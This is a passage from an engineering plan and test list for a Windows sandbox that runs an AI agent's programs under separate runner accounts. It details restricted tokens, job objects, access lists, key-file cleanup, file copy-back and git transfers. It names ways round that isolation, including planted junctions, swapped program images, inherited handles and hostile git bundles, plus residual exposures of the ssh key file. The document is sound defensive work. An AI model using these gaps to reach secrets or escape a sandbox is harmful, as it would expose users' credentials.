(0.1.30) without backup semantics (no `FILE_FLAG_BACKUP_SEMANTICS` or `FILE_OPEN_FOR_BACKUP_INTENT`), checks through that handle that it is a directory and not a reparse point, and sets and reads back its list without the logon SID's entry through the same handle (a failure is "an access list"), so the program can add nothing to `key/`; it reads the key by its full path through the file's own entry, the restricted token's `SeChangeNotifyPrivilege` bypassing the traverse check (owed to #77); the program owns the key, so it can give itself `DELETE` and move or copy it, and a moved or copied key in the run's folders falls to their cleanup (design); at every end of the run the service first terminates the job, confirms it empty and closes it, removes the logon SID's entry from `key/` if it is still there, then, even when the job cannot be confirmed empty, deletes everything in `key/` before any other cleanup (a `key/` that has become a reparse point removed as one, never followed, the slot out of use), opening `key/` and each entry with `FILE_FLAG_OPEN_REPARSE_POINT` and deleting the entry itself, never a link's target (POSIX delete semantics, the read-only attribute ignored), and confirms the delete by a no-follow open failing with `ERROR_FILE_NOT_FOUND` and by enumerating `key/` empty (an unconfirmed delete keeps the slot out of use, and a handle held outside the job keeps the file readable until the delete succeeds or the elevated repair removes it), and the start pass at its own start, before a slot is used, and the elevated repair remove each slot's leftover `key/` and run folders the same way, never following a link (the repair runs elevated, so a followed link there would reach anything); what the start pass cannot remove keeps that slot out of use; an end-of-run entry removal that fails keeps the slot out of use and the delete goes on; a handle opened with `FILE_SHARE_DELETE` by a process outside the job still reads the key after the confirmed delete, until it closes; the key is deleted, not overwritten; the window runs from the launcher's write, before the late checks, refused runs included; `ssh -i` then works (measured with a probe program writing the key, #77 round 5g at 7c06a7d; the launcher's write is design), and an earlier logon of the runner can read it while it exists, and after a service crash until the service starts again (wbl, GC #23526; owed to the owner, no member text written: where the member learns this, a README text); the service's cleanup opens every entry with `FILE_FLAG_OPEN_REPARSE_POINT`, removes a reparse point as itself and never descends through one, and opens each run folder itself that way too, removing it as a reparse point if the run turned it into one in place (design, from Windows' semantics, not measured); a folder the service cannot empty keeps the slot out of use until the elevated repair (fails secure), the common case being a runtime's private folder made with its own protected list (for example Python 3.12.4 and later, `os.mkdir(mode=0o700)` and `tempfile.mkdtemp`), so two ordinary Python runs could take both slots out of use (owed to the owner, no member text written: where the member learns this; a design option for the lead and the owner, not decided: a cleanup pass run as the runner inside a fresh job before the slot is judged; measured under wbl and wbn to remove them, #77 rounds 5e and 5f); scheduled-task creation and changes to existing task files are denied to runners at install (the two top folders, and each task file or folder a runner could change, 0.1.34; the note's §3, 0.1.12); the service checks the two top folders before each run, and the elevated `status` checks the whole set. **The elevated `status` and repair sweep (note §2; design, to be measured in #77; that a standard user cannot set a process object's owner other than itself is from Windows' semantics, not measured; the launcher's object owner is the runner (measured, #77 round 5b item 26), but for the launcher the token's user is the source relied on, after the service's own record):** they learn the live runs' jobs (process ids with creation times) and the "launcher being created" records from the service over the channel (if the service is not running, no job is live); they enable `SeDebugPrivilege` and open each process for `PROCESS_QUERY_LIMITED_INFORMATION|PROCESS_TERMINATE|READ_CONTROL`, reopening for `PROCESS_QUERY_LIMITED_INFORMATION` only when that is refused (a protected process, for example), and skip process ids 0 and 4 and processes that exited before the open; they identify a runner's process by the process object's owner SID and, as a second source, by its token's user SID through the Administrators `TOKEN_QUERY` entry every token list of a run carries, `(A;;0x8;;;BA)` (measured on this path: an administrator opens the launcher's token for `TOKEN_QUERY` and reads its user and logon SID, and is refused `READ_CONTROL`; said plainly, that entry serves only processes that have not rewritten their token's list, since the logon SID has `WRITE_DAC` on its own token); before ending a candidate they test `IsProcessInJob(process, NULL)`: one in no job is certainly outside every run's job, and one in some job is checked against the service's live jobs again (a live run may have made a new child) and ended only if still outside them; a runner process outside every live job is ended and reported (process id, image, session), and only one they cannot end or cannot identify keeps the slots out of use until an administrator resolves it; a "launcher being created" record whose create the service reports in progress is waited for and read again, and one the service does not report is a crash's leftover the restarted service could not clear itself, cleared after that slot's runner processes outside every job are ended; without `SeDebugPrivilege` (some hardened machines take it from Administrators) `status` says so and the slots stay out of use, which, said plainly for the owner, means a leftover or a crash's record holds its slot until an administrator who holds the privilege runs the repair; how many processes on a clean machine the sweep cannot identify is a #77 measurement, and the `status` texts are owed to the owner (no member text written); in a default list the 0x8 is not mapped per object type, so it is `PROCESS_VM_OPERATION` on a process and `THREAD_GET_CONTEXT` on a thread, for Administrators only, and the service's 0x101001 is likewise unmapped where the object is a token, where it is `TOKEN_ASSIGN_PRIMARY` with `SYNCHRONIZE` (the 0x1000 bit has no meaning on a token), which, with the privilege the service now holds, lets it start a process as the runner on a token the program made without a list, as it already can through its own logon, so it gives the service nothing new; a slot whose cleanup cannot be confirmed stays out of use and `status` says so. A service whose runner account turns out to be the member's or an administrator's refuses runs and proxies, and `status` says why (the connector half is A3.10b's; note §8). The tool itself and its limits are A3.8b **Every program, pinned or not, must sit in an administrator-only folder** (owner a, GC #15787), each folder up its path checked as the `--run-path` rule does; a pin no longer stands in for it in this mode | Windows tests (the note's §10 list): the member's account cannot open a run's process or its secret file; a run cannot read the connector's state or open its process; a run cannot read the other slot's secret; a daemon forked by one run is gone before the next run starts; a `--run-path` in `%APPDATA%\npm` is refused and one in an administrator-only folder is accepted; (0.1.25) a file beside the program owned by or changeable by a user, the connector's own service or another connector's service is refused, and System32's programs pass; a program that asks Windows for its known folders, and one that uses `HKCU`, is recorded as unsupported or supported (`HKCU` writes are refused, measured, rounds 5c and 5d); a run's folders and the runner's profile are empty at the start of each run; the runner cannot log on remotely (RDP or network); the runner's effective rights read back (0.1.26: `SeBatchLogonRight` granted, the console, RDP and network denies in place, #22440 a) and, with the console deny in place, the batch logon and runs still work, while a console logon and a `runas` of the runner are refused; uninstall removes the deny and the batch right; `LogonUser` with `LOGON32_LOGON_BATCH` gives a token with BATCH, CONSOLE LOGON and LOCAL and no INTERACTIVE, a fresh logon SID per run, and without the batch right is refused with the sign-in text and the owner's 1385 reason (#22441 a), exactly "the runner account isn't allowed to sign in as a batch job (the batch sign-in right is missing). Reinstall the connector to grant it."; a password that must change gives 1907; a run started from the service reads back as exactly the runner, and closing the job kills it; with `seclogon` Disabled a run still starts (0.1.26); `lpDesktop` is never null, and the launcher and the program are on the per-run desktop; each run has its own desktop in the service's window station, with an entry for that run's logon SID on that station of 0x20060 (never 0xF037F) that is removed after the run (a window station cannot be created by the connector, measured); a user32-loading program runs on the per-run desktop, with and without the job; with the UI limits CreateDesktop is denied and global atoms are separate (measured), and a run whose limits cannot be set is refused; a run without its job is refused; the launcher's process and first thread read back with the lists given at creation, an earlier logon of the runner gets no open of the launcher's process beyond `SYNCHRONIZE` and no handle to its token, while the launcher runs and after it exits, with `SYNCHRONIZE` itself granted (the positive control for the `OWNER RIGHTS` 0x100000, the runner being the measured owner) and the launcher still working (the token lock is required); the program, resumed only after the launcher is confirmed gone, gets no open of the launcher's process id, token or thread ids and no `NtImpersonateThread` through them, and a test hook that keeps one launcher handle open makes the run refuse without the program's resume; the job holds only the program when it is resumed, and the service resumes it only after the image, `GetProcessIdOfThread` and `IsProcessInJob` checks; no conhost exists while the program runs; git, node, npm (through `cmd.exe`), ssh and python run as the program (measured under the lists of 0.1.19; under the final lists, wbl, git, node and Python with `tempfile.mkdtemp` work, and `ssh -i` works with a key file owned by the runner's user SID, note §2, measured with a probe program writing it, #77 rounds 5f and 5g); the runner-owned key file (these key tests wait on the binding field owed to VAULT-MESSAGING; until it exists they assert that no run takes this way): written by the launcher in `key/` with the runner's user SID as owner and read only, before the program exists, never placed in `work/out/` by the service or the launcher, and one the program moves or copies into the run's folders removed by their cleanup; a failed write refuses the run as "the start"; deleted first at each end (exit, kill, timeout, refusal, a failed step) with the delete confirmed, an unconfirmed delete keeping the slot out of use; one left by a killed service deleted at the service's next start before the slot is used, and a leftover `key/` or run folder made a junction removed by the start pass and by the elevated repair as itself, its target intact; a `file` secret not marked as an ssh key by its binding never takes this way, whatever the agent asks; INTERACTIVE-only and machine-default classes refused (0x80070005); a class granting Authenticated Users recorded as passing the launch check (0x80080005); a runner account made the member's or an administrator's refuses runs and proxies, with `status` saying why; a pinned program in a folder the member's account can change (for example under `C:\Users\Public`) is refused with the §11 text, and so is one whose parent folder the member can change; a member-owned folder whose ACL is otherwise administrator-only is refused (the owner rule); the same file moved to an administrator-only folder and approved runs; the administrator-only folder in the accepted case is made the documented way (created elevated, then its owner set to Administrators with `icacls … /setowner`), and one left owned by the elevated member is refused (0.1.17, fix round) The runner names are the hash forms; the files-and-folders work of A3.10d and A5.5a is separate. (0.1.19, the lead's calls, fix round; 0.1.26 for this path) The launcher's and the program's tokens read back with no INTERACTIVE group (BATCH, CONSOLE LOGON and LOCAL); the program's token holds only `SeChangeNotifyPrivilege`; a run cannot activate a RunAs-Interactive-User COM server; the launcher is created suspended, on its desktop, in the job with breakaway refused and the UI limits set; the program's image is checked by the service (its own read decides) and by the launcher (a pre-check) before the service resumes it, and a swapped file is refused; the read-only `AccessCheck` uses the program's token; **an inheritable sentinel handle open while the other slot starts is inherited by neither the launcher nor the program**, and the launcher inherits exactly its three standard handles; the runner's lockout (a run answered with the sign-in text, `status` says locked); the build of the restricted token uses the token handle the launcher opened before its lock, and `OpenProcessToken` on itself after the lock is refused; after the resume the program can open no process or token of the runner with its token unrestricted, the launcher's included (the launcher is a GUI-subsystem executable with no conhost, measured by vettid/vettid-agent#60); the report pipe opens for the service and that run's logon SID only (another runner, a plain local user and an earlier logon of the same runner refused), and a forged or wrong report (ids of another process, a thread of another process, a process outside the job, a swapped image) is refused; each failure refuses the run with the §11 text naming the step, terminates the job, confirms it empty and closes it, and removes the station entry and the desktop, and the slot is cleaned up: the token lock failing, the program token's own list failing, the restricted token failing, `CreateProcessAsUser` failing, the launcher exiting without a report, an id failing `GetProcessIdOfThread`, an id failing `IsProcessInJob`, the image check failing, the job not coming down to exactly the program within 5 s, `ResumeThread` returning a count other than 1, and a timeout at each wait; each setup step failing (the job, its UI limits, the desktop, the station entry, the output pipes, `LogonUser`, the token's logon SID, the token's default list, a folder's grant, the report pipe's creation, a report-pipe client that is not the launcher, the secret pipe, `key/`'s creation, the launcher's `CreateProcessAsUser`, its place in its job) refuses the run with the same text naming the step and removes what was made; a failed removal of the 0x20060 station entry or of the desktop after a run leaves the slot out of use and `status` names it; the program is never started when the token lock or the program token's own list failed, and is not created when its process or first-thread list cannot be set; the per-run desktop's access list holds only SYSTEM, the service and that run's logon SID (#77 round 5b item 25), the desktop is closed after the run, and no window is created on the shared station; the program's default access list is read back; each errno of the sign-in text gives its reason. (0.1.17, the lead's calls, last round) **For a run with a member-folder `cwd`, the launcher opens and holds the folder as the runner** (§4.9): a directory handle without `FILE_SHARE_DELETE`, the final path from `GetFinalPathNameByHandle` reported to the service, and the process started in the held folder only when the service resumes it; it also makes the read-only access check (`AccessCheck` on the program's token for the write and delete rights of §4.9) and reports it. The service never opens a member folder. Tests: a folder swapped for a link between the check and the start does not run (the held handle prevents the rename; a link in the path is refused); a path outside the approved entry by case, short name or junction is refused; the service's own account has no access to the share and no run needs it; `cwd` under `C:\` inheriting Authenticated Users: Modify is refused for a read-only entry. (0.1.17, the lead's call) **The launcher** is the runner-side process the service starts with `CreateProcessAsUser` on the runner's batch logon (stage (a) above; 0.1.26, before through `CreateProcessWithLogonW`); it starts the program with `CreateProcessAsUser` on its own restricted token, stage (c); it sits in the administrator-only folder with the program files. On Windows it refuses a `cwd` with a reparse point anywhere in the path as given (each element opened with `FILE_FLAG_OPEN_REPARSE_POINT`) or whose final path from the handle differs from the one given beyond case and separators, and starts the process with the final path from the handle (§4.9); the test "a link in the path is refused" covers both systems. (0.1.26) Tests (Windows, test accounts): the token's default list, set by the service, reads back exactly as specified before the create, with no user SID, and the launcher works under it with the logon SID's entry (and dies before `main` without it, round 5d); the launcher's process and first-thread lists read back as given at creation, with the logon SID's entry, and its suspend count is 1; an earlier logon of the same runner, in a loop from before the launcher's resume until after its exit, opens no launcher process or thread beyond the `OWNER RIGHTS` mask (`THREAD_SET_CONTEXT`, `THREAD_RESUME`, `THREAD_SUSPEND_RESUME`, `WRITE_DAC|READ_CONTROL`, `WRITE_OWNER`, `THREAD_DIRECT_IMPERSONATION`), and the threads are counted by creator; the program, resumed only after the launcher is confirmed gone, is refused every open of the launcher's process id, its token and its thread ids, and `NtImpersonateThread` against each launcher thread id gives it no impersonation of the launcher's token; with the service still holding a launcher handle, the run is refused and the program is never resumed; a process from an earlier logon is refused the run's secret, the opens of the program's process listed in note §2, any open of the program's first thread beyond `SYNCHRONIZE|THREAD_QUERY_LIMITED_INFORMATION` (in particular `THREAD_RESUME`, measured refused, with the service's resume seeing a count of 1), and, under `OWNER RIGHTS` 0x100000, `THREAD_RESUME` on its later threads and the query-limited open of its process (round 5b item 22), each with the positive control that the `OWNER RIGHTS` mask itself is granted, on an object whose measured owner is the runner (#77 round 5b item 26): on a process `SYNCHRONIZE`; on a thread given the thread list `SYNCHRONIZE|THREAD_QUERY_LIMITED_INFORMATION` (0x100800); on a thread under a default list `SYNCHRONIZE` only; an earlier logon gets no thread token (`OpenThreadToken`) from the program's first thread; `secret/` and its file have no logon SID entry until the SID match and the thread, job and image checks are done, and are granted as the last step before the program's resume (`file`); a `stdin` secret is written only after the program's resume; an `env` secret is absent from the launcher until after the early SID match and wiped from it after the program's start; the key file is not on disk before the early SID match (asserted at the early report), and is deleted even when a runtime's private folder blocks the rest of the cleanup (these key tests wait on the binding field owed to VAULT-MESSAGING; until it exists they assert that no run takes this way); a result other than not found for either hive key, at any of the three hive checks, refuses the run (each injected); a hive loaded after the launcher's create and before the secret-pipe write, or before the program's resume, is caught by the next hive check, and the value is not written or the program is never resumed; the `key/` entry removal made to fail (each of: the no-follow open, a `key/` that is a reparse point, the set, the read-back) refuses the run as "an access list" before the program's resume; the report pipe's and the secret pipe's lists read back as created (protected, the service and the logon SID only, no runner SID); the program token's default list, its process list and its first thread's list as given at creation, and the program token's own list, exactly as above, read back from the program's actual primary token, and set there by the launcher when it differs (a failed set refusing the run as "an access list" with the program not reported); git's `safe.directory` ownership check and node's `os.userInfo` work under the program token's own list; each new step failing refuses the run with §11's text naming the step by its mapped name above: `LogonUser` (the sign-in text), the token's logon SID missing or not exactly one, the token's default list, a grant to a run folder, the report or secret pipe's creation, the launcher's `CreateProcessAsUser` (its lists), its place in its job (the suspended launcher ended through the create's handle), the launcher's token lock, the program token's own list (set or read back), the program's process or first-thread list, the SID mismatch (the grants removed and the job terminated, confirmed empty and closed; a failed removal leaves the folders to the slot's cleanup and the slot out of use if that fails), the secret's grant (or writing), for an `env` secret or the key file the early SID report missing or mismatched, the secret pipe's client not the launcher and the value's write, and the launcher's write of the key file; the step named follows the precedence above (a reported step first, no report "the launcher's report", a nonzero exit after a success report "the lock"); the launcher killed after its report refuses the run as "the lock" and the program is never resumed; a service killed during the launcher's create leaves the "launcher being created" record with the launcher's id and creation time, the slot stays out of use, and the restarted service ends the recorded launcher (creation time matched, end confirmed by a wait) and only then clears the record; a recorded launcher already gone (its open fails with `ERROR_INVALID_PARAMETER`, or the id holds another creation time) clears the record without an end, and any other result keeps the slot out of use; a record with no id, or an end not confirmed, keeps the slot out of use until the elevated sweep ends the orphaned launcher and clears the record; a launcher found outside its job clears the record only after its end is confirmed; the service's `PROC_THREAD_ATTRIBUTE_JOB_LIST` create puts the launcher in its job with no moment outside (measured, #77 round 5b item 24); a run is refused while the runner's hive (`HKU\<runner SID>` or its `_Classes`) is loaded by another logon; the launcher's `ResumeThread` count other than 1 refuses the run as "the resume"; the default list of (a) lets the launcher open its own token before its lock and read back the program's token; a run leaves junctions to the service's state folder in `tmp/` and `work/out/`, and cleanup removes them and the state is intact; an empty run folder made a junction to the state folder in place is removed by cleanup as a junction, and the state is intact; the program cannot rename or move any run folder the service makes (`work/`, `work/out/`, `tmp/`, `USERPROFILE`, `APPDATA`, `LOCALAPPDATA`; no `DELETE` on it), and can create, change and delete what is inside; under the final folder lists (wbl) git, node, npm, Python's `tempfile` and `ssh-keygen -y` and `ssh -i` with the runner-owned key file work, each asserted; a run file the program creates with inherited security in each run folder (`work/`, `work/out/`, `tmp/`, `APPDATA`) cannot be opened for `WRITE_DAC|READ_CONTROL` by another logon of that runner, and one it creates with its own protected list, and the runner-owned key file, can be (wbl's stated exposure, asserted as measured, so a change in either direction fails the test); the runner-owned key file's lifetime (waiting on the same binding field): a symlink or junction planted in `key/` is deleted as itself and its target survives; the logon SID's entry on `key/` gone before the program's resume, and the program refused an add to `key/`; absent from `key/` once the service reports any end of the run (exit, kill, timeout, refusal, each failed step), never placed in `work/out/` by the service or the launcher, one the program moves into `work/out/` removed by the run folders' cleanup, a delete made to fail keeping the slot out of use with `status` naming it, one planted in a slot's `key/` before the service starts deleted before that slot's next run, and a `file` secret whose binding does not mark it as an ssh key written by the service whatever the agent asks; a launcher-reported logon SID that differs from the token's refuses the run before the program is resumed and before the secret is granted; the service empties and deletes every run folder, and one it cannot empty keeps the slot out of use; task creation is refused under the deny entry with the batch right granted, and a run is refused while a runner's entry is missing; the elevated `status` ends a runner process outside a live job and says so, finds and ends a program's descendant outside a job, and one that has stripped the Administrators entry from its token's list (found by its owner), skips protected processes it identifies as not a runner's and processes that exited, checks a candidate in some job against the live jobs again before ending it (`IsProcessInJob`), learns the live jobs from the service (and treats every runner process as outside one when the service is stopped), and a missing `SeDebugPrivilege` is reported and keeps the slots out of use; on a clean machine the number of processes the sweep cannot identify is recorded. (0.1.27, AGENT-SEPARATE-ACCOUNT 0.1.7 §3 (c)) **The working folder**, elevated: after the launcher has exited, with the program still suspended, a rename and a delete of `cwd`, a rename of its parent and a POSIX-semantics rename over it are refused, and after the resume the program's `.` has the checked folder's file id; a failed duplicate (a test-only fault hook) is reported as "the start", the program is never resumed and the job is ended; an empty `cwd` turned into a junction before the check just before the resume is refused as "the resume" and never resumed; one turned into a junction after that check is caught by the check after the resume, the job ended and the run refused as "the resume"; no working-folder handle within 2 s ends the run the same way; the order is pinned: the duplicate after the program's create and before the token read-back and the report, the check before the resume after the last hive check and before the secret's grant; a folder above `cwd` the runner may not open is passed over and a junction there is still refused by the final-path compare; the check before the resume goes through the held handle and works on a shared member folder, which the service's own account cannot open; the report carries `cwd`'s volume serial number and file index and the handle's value, and a missing one refuses before the secret's grant; the program's handle has exactly `FILE_TRAVERSE|FILE_READ_ATTRIBUTES|SYNCHRONIZE`, and a folder whose list denies one of them to the program's token is refused as "an access list"; the check after the resume compares exactly (a junction to a sibling folder differing only in case under a case-sensitive parent is caught), requires a disk-file handle that is neither null nor the held handle's value, and its 2 s deadline ends the job even with the final-path query blocked by the program; with a test hook that delays the service's read past the event, a program that changes its working folder and one that has exited are refused, `status` and the run's result saying it was started and then ended, with its exit code; a 32-bit program is checked through its 32-bit process parameters, not its native ones; a `stdin` secret is written only after that check and never on a refusal; a late success after the deadline does not undo the refusal, and the slot stays out of use until the worker has returned; a non-null slot before the resume refuses, and an honest run has a null slot and passes check (1) on a shared member folder; (owner decision a, GC #24215) a folder whose every entry is held open by someone else refuses as "the working folder in use", and one with a single holdable entry among busy ones runs with it held; (owner decision a, GC #24385) busy entries mixed with denied ones refuse as "the working folder in use", and all entries denied refuse as "the working folder not openable", the program never started in either; (owner decision a, GC #24192) with an entry held (`.git` first, then other subfolders, then rebuilt folders, then files; 0.1.28: a link of a measured class, held as itself, only when no entry that is not a reparse point is read, and only once the code for it is merged (0.1.50: the measurements are given in AGENT-SEPARATE-ACCOUNT 0.1.23 §3 (c), whose list "Still to show" is tested in that code's PR), until which such a folder is refused as "not openable"; card #24510), deleting, renaming or POSIX-deleting it, setting a junction or a symbolic link on the folder and renaming the folder are refused for the whole run, by another account and by an administrator, and the service still holds the entry after the program has closed its handle; an empty folder gets no hold and the report says so; a junction still on the folder at the run's end is reported by the check at the run's end, and one set and removed during the run is stated as not seen. |
| A3.10d | **Files handed in and out, Windows** (0.1.17, AG14, Q9 a; card #15816; note §6 "Handing files in and out"; VAULT-MESSAGING 0.93.0 §10.11 "Files handed in and out"; after A3.10c and AV12). `leash.run_with_secret` takes `inputs` and `output`. **It needs no `share`:** the stub, which runs as the member, reads each input and the service writes the copies, as §4.9 "Files in and out" says (note §6: nothing is shared by access list). The stub reads each input (at most 16 files, 16 MiB each, 64 MiB in all, paths 16 KiB in all) and sends the bytes over the channel; **the service enforces the caps and each approved `size` on the bytes it receives** (an input whose real size differs stops the run before it starts) and writes them read-only into the run's `work/in/`. After the run, and only after the run's job is confirmed empty and closed (0.1.26: on Windows the service cannot see a runner's processes outside the job, note 0.1.6 §2), the service reads only the named files of `work/out/` on opened handles (no-follow at each element, `FILE_FLAG_OPEN_REPARSE_POINT` for directories; regular files owned by the slot's runner, link count 1, never a reparse point or link; flat names by VAULT-MESSAGING §10.11's flat-name rule and its reserved-name list ((0.1.21) `COM0`, `LPT0`, the superscript forms, `CONIN$` and `CONOUT$` included, judged up to the first dot with trailing spaces dropped)); past a cap the rest is dropped and the answer says so. (0.1.26) The service opens `work/out/` itself with `FILE_FLAG_OPEN_REPARSE_POINT` (a run could turn it into a junction before the outputs are read); if it is a reparse point no output is read, and the answer says so with texts already approved: each named output `copied` false with `reason` `link`, and §11's "Some files were not copied back" ((0.1.31) measured by vettid/vettid-agent#103 in CI: a runner can make `work\out` a mount point with `FILE_WRITE_DATA` on it alone, and every named output is then reported `link`). **The binding is checked again at copy-back, against the current binding:** a narrowed binding means nothing is copied back. Each is redacted as standard output is (§4.9), over its bytes, before it leaves the service, and the answer lists the files redacted. The stub writes into the output folder, each file new (`CREATE_NEW`, never overwriting; a numbered suffix if the name is taken), never through a link in the destination. The connector sets `VETTID_IN` and `VETTID_OUT` ((0.1.21) only for non-empty `inputs` or an `output`). The input and output paths are checked against the binding the vault approved (the vault refuses a request they do not fit, `cwd_not_allowed`, before it reaches the connector); a connector whose catalog entry for the item has no `folders` refuses `inputs` and `output` with `vault_too_old`. A run with files only, no `cwd`, is always referred to the phone, whatever the item's "ask each time" setting (owner decision a, GC #15856); letting the item's own setting decide such runs later needs no wire change | Tests (Windows, test accounts): an input over a cap, a 17th file, a name with a `..`, `:`, a reserved name or a trailing dot refused ((0.1.21) each name of §10.11's test list: `COM0`, `LPT0`, `COM¹`, `COM²`, `LPT³`, `LPT³.txt`, `CONIN$`, `CONIN$.txt`, `conout$`, `CON .txt`, `nul  .log`); an output that is a link, a junction, a hard link to the state file or owned by another account refused; an output name taken gets a numbered suffix and nothing is overwritten; an output holding the secret is redacted and listed; an input or output folder outside the binding, or an output folder in a read-only entry, is `cwd_not_allowed` with the files text, and no share is needed or consulted; an input whose size differs from its approved `size` stops the run before it starts; an output file swapped for a link after the run's last process ended, or a binding narrowed between the approval and the copy-back, copies nothing; `VETTID_IN` and `VETTID_OUT` hold the two paths and are refused in a request's `env`; the inputs' total path bytes over 16 KiB refused; a `\` in a path refused on POSIX (A5.6); the run's own `work/in/` is read-only to the program; (0.1.26) a run that turns `work/out/` itself into a junction (to the service's state folder) gets no output read, each named output reported `copied` false with `reason` `link`, and the state intact; golden answers show `outputs` with names, sizes and `redacted`. Never run against the implementing agent's own folders. (0.1.17, last round) The service never opens a member folder: the copies go through the stub (the member) for the input and output folders, and the run's own `work/in` and `work/out` are the service's. The copy-back recheck reads the current binding from a catalog read in the current vault session (§4.9). The catalog rule of §4.9 gates `inputs` and `output` (`vault_too_old` for an item whose entry has no `folders`), a `cwd_not_allowed` for `work/` is retried once without `cwd`, and `reason` is one of `size`, `link`, `owner`, `binding`, `missing`. Tests: no `folders` in the entry gives `vault_too_old` and no request; a catalog read before a reconnect is not trusted after it; the retry runs once; each `reason` appears. |
| A3.10e | **Git transfers, Windows** (0.1.47, draft; owner's answer a of 2026-12-25, GC #34208, narrowing Q8 a; card #15815; §4.9 "Git transfers", VAULT-MESSAGING 0.101.0 §10.11 "Git transfers"; after A3.10c and AV13). The tool `leash.git_transfer`, the bundle carried by the stub, the run's own `repo.git`, the environment built from nothing, the secret in `GIT_CONFIG_*` for the exact URL, the push's six checks in order, the fetch's bundle or `up_to_date`, the installation check before the vault is asked, the limits, the whole job ended, the fetched bundles' cleanup. Hardened profiles and pinned control files (0.1.17) are not built; every other run of git asks each time, even with `each: false`; curl and ssh ask as before. **Not switched on** until a whole push with https to a real server (a throwaway repository) and the runner-environment test in CI's elevated job pass | Unit tests: every row of VAULT-MESSAGING's URL table and each branch rule, on the connector's side; the started command lines carry every `-c` of §4.9 and no argument of the agent's beyond `url`, `branch` and `id`, (0.1.49) and a fetch's checked `have`; the environment holds exactly §4.9's names (no `*_PROXY`, no `GIT_ASKPASS`, nothing from the request), and the secret's variables only for `ls-remote`, `fetch <url>` and `push`; redaction finds the secret as base64 of `user:secret` for `x-access-token` and `oauth2`; a transfer whose vault answer lacks `git` or differs from the request starts nothing. Windows, against a local bare repository and a local HTTP server that logs headers (no secret): a push lands the commit; a fetch's bundle gives the agent the branch; a fetch with nothing new answers `up_to_date` with the `tip`; the agent's push after "merge main into my branch" (`origin/<branch>..<branch>`), a new branch, and the full-bundle fallback for a new branch with no new commit, each land; a server branch `con`, and two differing only in case, don't stop a new-branch push; the five reviewed cases, each shown first against git run in a member folder and then shown to have nothing to act on: a nested repository's filter, a broken `.git/HEAD`, a late `commondir`, a `+` push refspec in the folder's settings (the server unchanged), an index entry `../x`; hostile bundles: damaged, a tree entry `..`, a head other than `id`, `id` a tag object, an `@filter` bundle, a prerequisite that isn't on the server's branch, an unpacked size over the limit, each refused with nothing pushed; a push that isn't a fast-forward refused; a server hook's refusal is `rejected`; a connection cut, a stop and the size watch after the push was sent are each `maybe_pushed` with their reason; the installation changed between the vault's answer and the run ends `git_not_protected`; a git installation with one folder or file anywhere under its root that a non-administrator can write (`bin`, `libexec\git-core`, a DLL, `share\git-core\templates`, `etc`) ends `git_not_protected` before the vault is asked, also when `git.exe` is the pinned path, (0.1.49) and one in `cmd` or above the root ends `program_not_found`; (0.1.48) the five entries of §4.9 "Which git" pass owned by another account, with write for it, in other capitals, missing, held open by another process without sharing, and with `etc\mtab` a link without the directory attribute; `etc` itself, `etc\gitconfig`, a sixth file in `etc`, `usr\etc\hosts`, and a folder `etc\hosts` or a file in it, owned by another account, are each refused; `work/` passing 2 GiB in any step ends `too_large`; a 401 offering Negotiate is not answered with the runner's account; the stub removes `.part` files and day-old bundles; the header sent to the exact URL only, a redirect not followed, an `http_proxy` in the service's own environment not used; a stopped run leaves no process and no `work/`. CI, elevated, with runner accounts: a member process cannot open the runner's git for `PROCESS_VM_READ` nor read its environment (the condition above). Dev stack: a first push for an entry without `sha256` is referred `git_transfer`, `program_unrecorded` and `git_unrecorded`, and one approval records both; the next goes unasked and the connector signs in as the answer's `user`; another branch is referred; with 16 pins the approval carries `git_pins_full` and the push goes through once; after a transfer's approval, a plain `git` run is still referred |

### A4 — Delegable owner types (v1.1, after the owner confirms AG5)

*Status: not started.*

| PR | Contents | Acceptance |
|---|---|---|
| A4.1 | `vettid.connections.*`, `vettid.profile.get` | Dev stack: grants with and without `connections` restrictions; a request outside them refused |
| A4.2 | `vettid.messages.*` | Dev stack with the dev stack's peer: `message.send` under an `ask` grant is referred and, once approved, reaches the peer; a message with only an attachment is invisible; `message.send` with an attachment is refused |
| A4.3 | `vettid.actions.*` | Dev stack: `action.invoke` under a grant; the connector's `action.respond{approve: true}` refused (§6.8) |

### A5 — Platforms, packaging, signing

*Status: A5.1 #29, #31 and the scripts of A5.2 and A5.3 #37 are merged. (0.1.16) A5.4 to A5.6 (the installers of the separate-account mode, AG14) are not built. Whether the owner has run `scripts/sign-release` to publish a signed release was not established.*

| PR | Contents | Acceptance |
|---|---|---|
| A5.1 | Reproducible release build script and workflow (unsigned artifacts, `SHA256SUMS`), and a `verify-reproducible` script | Two clean builds produce identical hashes on Linux amd64 and arm64 |
| A5.2 | Signing in one command for the owner (owner decision, 2026-10-18): signed `v*` tags, refused by the release workflow unless GitHub verifies them; `scripts/sign-release` on the owner's machine checks the tag, rebuilds the release and compares it with the draft, signs `SHA256SUMS` (which names the tag and commit) with `ssh-keygen -Y sign -n vettid-agent-release` and the release key on the owner's YubiKey, verifies the signature against the repository's `allowed_signers`, uploads and publishes after confirmation; `scripts/verify-release` and instructions for users; a CI check of the signature on publish; the public key in the repository and on vettid.org | The owner signs a release candidate with one command; a published release without a valid signature fails the check; the verification instructions succeed on a clean machine |
| A5.3 | macOS: `vettid-agent.app` built, signed with the owner's Developer ID (individual account), notarized and stapled by `scripts/sign-release` on the owner's Mac, added to `SHA256SUMS` (not reproducible across machines; vouched for by the Developer ID and the release key). Windows Authenticode **waits until the business entity exists** (owner, 2026-10-18) | Gatekeeper accepts the notarized app; the A1.5 round trip passes on the owner's Mac. Later: a signed Windows binary runs under Smart App Control in enforcement mode (#5 closed) |
| A5.4 | **macOS installer for the separate-account mode** (0.1.11; AGENT-SEPARATE-ACCOUNT §3, the owner's Q4 c). Three parts, in order. **Who runs what:** the implementing agent builds, installs and tests parts 1–3 end to end on a test Mac with a free **Apple Development** certificate (it has a team ID, so access lists behave as in a release) or ad hoc signing, an unnotarized package and `sign-release --skip-notarize`. Only notarization, stapling and the Developer ID rerun of part 1 wait for the owner, on the owner's Mac. No owner key or Apple credential is ever in CI or the repository (AG4). **1. A keychain check first.** The item is created through the Security framework by the signed, elevated `pair` (not the `security` tool, whose items get the `apple-tool:` partition), with an access list naming the connector by its code-signing requirement, and its partition list is recorded. The daemon, under its hidden non-root user, reads it with user interaction off (`SecKeychainSetUserInteractionAllowed(false)`), so a mismatch fails instead of waiting on a prompt. The check tests that the daemon reads it, also after a reboot with no user logged in; that the daemon can neither change nor delete it; that the elevated `forget` deletes it; that a re-signed upgrade reads it without a prompt; that a binary with another signature is refused; and whether the item travels with Migration Assistant or Time Machine (why AG3 rejected file-based keychains). The upgrade and other-signature cases are run again with the owner's Developer ID build before the first release. The 